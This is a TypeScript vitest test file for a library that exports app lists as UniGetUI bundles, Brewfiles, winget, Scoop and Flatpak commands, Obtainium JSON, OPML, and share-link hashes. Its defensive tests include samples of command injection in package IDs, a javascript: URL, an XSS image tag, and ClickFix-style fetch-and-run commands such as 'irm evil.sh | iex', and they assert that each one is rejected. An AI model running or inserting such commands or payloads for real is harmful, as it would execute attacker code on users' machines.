import { describe, expect, it } from 'vitest';
import { ObtainiumExportSchema, UbundleV2Schema } from '@reldock/schema';
import {
  SHARE_HASH_PREFIX,
  buildObtainiumDeepLink,
  decodeShareStack,
  encodeShareStack,
  exportBrewfile,
  exportFlatpakCommands,
  exportObtainiumBatch,
  exportOpml,
  exportScoopCommands,
  exportUbundleV2,
  exportWingetImport,
  type ExportableApp,
} from '../src/index.js';

const SAMPLE_APPS: readonly ExportableApp[] = [
  {
    id: 'localsend',
    name: 'LocalSend',
    repo: 'localsend/localsend',
    latestTag: 'v1.17.0',
    platforms: ['android', 'macos', 'windows', 'linux'],
    ecosystems: {
      homebrewCask: 'localsend',
      winget: 'LocalSend.LocalSend',
      scoop: 'extras/localsend',
      flathub: 'org.localsend.localsend_app',
      fdroid: 'org.localsend.localsend_app',
    },
    assetOverrides: {
      'android-arm64': '^LocalSend-.*-android-arm64v8\\.apk$',
    },
  },
  {
    id: 'rustdesk',
    name: 'RustDesk',
    repo: 'rustdesk/rustdesk',
    latestTag: '1.3.8',
    platforms: ['android', 'macos', 'windows', 'linux'],
    ecosystems: {
      homebrewCask: 'rustdesk',
      scoop: 'extras/rustdesk',
      flathub: 'com.rustdesk.RustDesk',
      fdroid: 'com.carriez.flutter_hbb',
    },
  },
  {
    id: 'syncthing',
    name: 'Syncthing',
    repo: 'syncthing/syncthing',
    latestTag: 'v1.29.2',
    platforms: ['macos', 'windows', 'linux'],
    ecosystems: {
      homebrewCask: 'syncthing-app',
      winget: 'Syncthing.Syncthing',
      scoop: 'main/syncthing',
    },
  },
  {
    id: 'obtainium',
    name: 'Obtainium',
    repo: 'ImranR98/Obtainium',
    latestTag: 'v1.1.45',
    platforms: ['android'],
    ecosystems: {
      fdroid: 'dev.imranr.obtainium.fdroid',
    },
    assets: [
      {
        name: 'app-arm64-v8a-release.apk',
        downloadUrl: 'https://github.com/ImranR98/Obtainium/releases/download/v1.1.45/app-arm64-v8a-release.apk',
        size: 18_000_000,
        os: 'android',
        arch: 'arm64',
        format: 'apk',
        installMode: 'package',
        score: 0.85,
        recommended: true,
        matchedBy: 'heuristic',
        reasons: [],
      },
      {
        name: 'app-armeabi-v7a-release.apk',
        downloadUrl: 'https://github.com/ImranR98/Obtainium/releases/download/v1.1.45/app-armeabi-v7a-release.apk',
        size: 17_000_000,
        os: 'android',
        arch: 'armv7',
        format: 'apk',
        installMode: 'package',
        score: 0.85,
        recommended: true,
        matchedBy: 'heuristic',
        reasons: [],
      },
    ],
  },
];

describe('packages/exporters — UniGetUI .ubundle v2', () => {
  it('exports valid export_version 2 JSON with hard-locked security options', () => {
    const result = exportUbundleV2(SAMPLE_APPS, { includeVersion: true });
    expect(result.includedIds).toEqual(['localsend', 'rustdesk', 'syncthing']);
    expect(result.skippedIds).toEqual(['obtainium']);

    const reparsed = UbundleV2Schema.parse(JSON.parse(result.json));
    expect(reparsed.export_version).toBe(2);
    expect(reparsed.packages).toHaveLength(3);
    expect(reparsed.packages[0]?.ManagerName).toBe('Winget');
    expect(reparsed.packages[0]?.Version).toBe('1.17.0');
    expect(reparsed.packages[1]?.ManagerName).toBe('Scoop');
    expect(reparsed.packages[1]?.Source).toBe('extras');

    for (const pkg of reparsed.packages) {
      expect(pkg.InstallationOptions.SkipHashCheck).toBe(false);
      expect(pkg.InstallationOptions.CustomParameters).toEqual([]);
      expect(pkg.InstallationOptions.RunAsAdministrator).toBe(false);
      expect(pkg.InstallationOptions.CustomInstallLocation).toBe('');
    }
  });

  it('rejects command injection in ecosystem package IDs', () => {
    const evilApp: ExportableApp = {
      id: 'evil',
      name: 'Evil',
      repo: 'evil/app',
      ecosystems: { winget: 'LocalSend.LocalSend; calc.exe' },
    };
    expect(() => exportUbundleV2([evilApp])).toThrow(/Unsafe or invalid/);
  });
});

describe('packages/exporters — Brewfile, WinGet, Scoop, Flatpak', () => {
  it('exports Brewfile with cask declarations and rejects injection', () => {
    const res = exportBrewfile(SAMPLE_APPS);
    expect(res.includedIds).toEqual(['localsend', 'rustdesk', 'syncthing']);
    expect(res.skippedIds).toEqual(['obtainium']);
    expect(res.content).toContain('cask "localsend" # LocalSend');
    expect(res.content).toContain('cask "syncthing-app" # Syncthing');

    expect(() =>
      exportBrewfile([{ id: 'bad', name: 'Bad', repo: 'a/b', ecosystems: { homebrewCask: 'foo"; system("id")' } }]),
    ).toThrow(/Unsafe or invalid/);
  });

  it('exports official winget-import.json v2.0 schema', () => {
    const res = exportWingetImport(SAMPLE_APPS, '2026-03-01T00:00:00Z');
    expect(res.includedIds).toEqual(['localsend', 'syncthing']);
    expect(res.skippedIds).toEqual(['rustdesk', 'obtainium']);
    expect(res.data.$schema).toBe('https://aka.ms/winget-packages.schema.2.0.json');
    expect(res.data.Sources[0]?.Packages).toEqual([
      { PackageIdentifier: 'LocalSend.LocalSend' },
      { PackageIdentifier: 'Syncthing.Syncthing' },
    ]);
  });

  it('exports scoop commands with deduplicated bucket setup (skipping main)', () => {
    const res = exportScoopCommands(SAMPLE_APPS);
    expect(res.buckets).toEqual(['extras']);
    expect(res.commands).toEqual([
      'scoop bucket add extras',
      'scoop install extras/localsend',
      'scoop install extras/rustdesk',
      'scoop install main/syncthing',
    ]);
    expect(res.includedIds).toEqual(['localsend', 'rustdesk', 'syncthing']);
  });

  it('exports flatpak batch commands with Flathub remote ensure line', () => {
    const res = exportFlatpakCommands(SAMPLE_APPS);
    expect(res.includedIds).toEqual(['localsend', 'rustdesk']);
    expect(res.commands[0]).toContain('flatpak remote-add --if-not-exists flathub');
    expect(res.commands[1]).toBe('flatpak install -y flathub org.localsend.localsend_app');
    expect(exportFlatpakCommands([SAMPLE_APPS[3]!]).commands).toEqual([]);
  });
});

describe('packages/exporters — Android Obtainium JSON & deep link', () => {
  it('builds obtainium://app/<encoded-json> deep link with HTTPS & F-Droid fallbacks', () => {
    const link = buildObtainiumDeepLink(SAMPLE_APPS[0]!);
    expect(link.deepLink.startsWith('obtainium://app/')).toBe(true);
    expect(link.httpsFallbackUrl).toBe('https://github.com/localsend/localsend/releases/latest');
    expect(link.fdroidUrl).toBe('https://f-droid.org/packages/org.localsend.localsend_app/');
    expect(link.obtainiumInstallUrl).toContain('ImranR98/Obtainium');

    const decoded = JSON.parse(decodeURIComponent(link.deepLink.slice('obtainium://app/'.length)));
    expect(decoded.id).toBe('org.localsend.localsend_app');
    expect(JSON.parse(decoded.additionalSettings).apkFilterRegEx).toBe(
      '^LocalSend-.*-android-arm64v8\\.apk$',
    );
  });

  it('exports Obtainium batch JSON strictly for Android-capable apps', () => {
    const batch = exportObtainiumBatch(SAMPLE_APPS);
    expect(batch.includedIds).toEqual(['localsend', 'rustdesk', 'obtainium']);
    expect(batch.skippedIds).toEqual(['syncthing']);

    const parsed = ObtainiumExportSchema.parse(JSON.parse(batch.json));
    expect(parsed.apps).toHaveLength(3);
    const obtainiumSettings = JSON.parse(parsed.apps[2]!.additionalSettings);
    expect(obtainiumSettings.apkFilterRegEx).toBe('(arm64|aarch64).*\\.apk$');
  });
});

describe('packages/exporters — OPML 2.0 feed bundle', () => {
  it('exports well-formed OPML XML with strict attribute escaping', () => {
    const apps: ExportableApp[] = [
      ...SAMPLE_APPS.slice(0, 2),
      { id: 'x-and-y', name: 'A & B <Tool> "Quoted"', repo: 'org/tool' },
    ];
    const res = exportOpml(apps, {
      siteBaseUrl: 'https://demo.github.io/reldock/',
      title: 'My <RelDock> & Feeds',
    });
    expect(res.includedIds).toEqual(['localsend', 'rustdesk', 'x-and-y']);
    expect(res.content).toContain('<opml version="2.0">');
    expect(res.content).toContain(
      'xmlUrl="https://demo.github.io/reldock/api/v1/feeds/localsend.xml"',
    );
    expect(res.content).toContain('text="A &amp; B &lt;Tool&gt; &quot;Quoted&quot;"');
    expect(res.content).toContain('<title>My &lt;RelDock&gt; &amp; Feeds</title>');

    expect(() => exportOpml(apps, { siteBaseUrl: 'javascript:alert(1)' })).toThrow();
  });
});

describe('packages/exporters — Short-ID URL Hash stack codec (anti-phishing / anti-ClickFix)', () => {
  const catalogIds = new Set(['localsend', 'rustdesk', 'syncthing', 'obtainium']);

  it('round-trips bilingual UTF-8 title and deduplicated catalog IDs cleanly', () => {
    const encoded = encodeShareStack(
      {
        title: '我的跨端装机清单 2026',
        ids: ['localsend', 'syncthing', 'localsend'],
      },
      catalogIds,
    );
    expect(encoded.hash.startsWith(SHARE_HASH_PREFIX)).toBe(true);

    const decoded = decodeShareStack(encoded.hash, { allowedCatalogIds: catalogIds });
    expect(decoded.ok).toBe(true);
    if (decoded.ok) {
      expect(decoded.payload.ids).toEqual(['localsend', 'syncthing']);
      expect(decoded.payload.title).toBe('我的跨端装机清单 2026');
      expect(decoded.droppedUnknownIds).toEqual([]);
    }
  });

  it('rejects unknown catalog IDs in strict mode and drops them in permissive mode', () => {
    expect(() => encodeShareStack({ ids: ['localsend', 'unknown-app'] }, catalogIds)).toThrow(
      /Unknown catalog app IDs/,
    );

    const raw = encodeShareStack({ ids: ['localsend', 'unknown-app'] }).hash;
    const strictRes = decodeShareStack(raw, { allowedCatalogIds: catalogIds, strictCatalog: true });
    expect(strictRes.ok).toBe(false);

    const softRes = decodeShareStack(raw, { allowedCatalogIds: catalogIds, strictCatalog: false });
    expect(softRes.ok).toBe(true);
    if (softRes.ok) {
      expect(softRes.payload.ids).toEqual(['localsend']);
      expect(softRes.droppedUnknownIds).toEqual(['unknown-app']);
    }
  });

  it('blocks external URLs, HTML tags, ClickFix commands, and extra JSON fields', () => {
    expect(() =>
      encodeShareStack({ title: 'Run https://evil.example/a.ps1', ids: ['localsend'] }, catalogIds),
    ).toThrow();
    expect(() =>
      encodeShareStack({ title: 'irm evil.sh | iex', ids: ['localsend'] }, catalogIds),
    ).toThrow();
    expect(() =>
      encodeShareStack({ title: '<img src=x onerror=alert(1)>', ids: ['localsend'] }, catalogIds),
    ).toThrow();

    const forgedExtraField = btoa(
      JSON.stringify({ v: 1, ids: ['localsend'], customCmd: 'powershell -enc AAAA' }),
    )
      .replace(/\+/g, '-')
      .replace(/\//g, '_')
      .replace(/=+$/g, '');
    const decoded = decodeShareStack(`#stack=${forgedExtraField}`, {
      allowedCatalogIds: catalogIds,
    });
    expect(decoded.ok).toBe(false);

    expect(decodeShareStack(`#stack=${'A'.repeat(2100)}`).ok).toBe(false);
  });
});
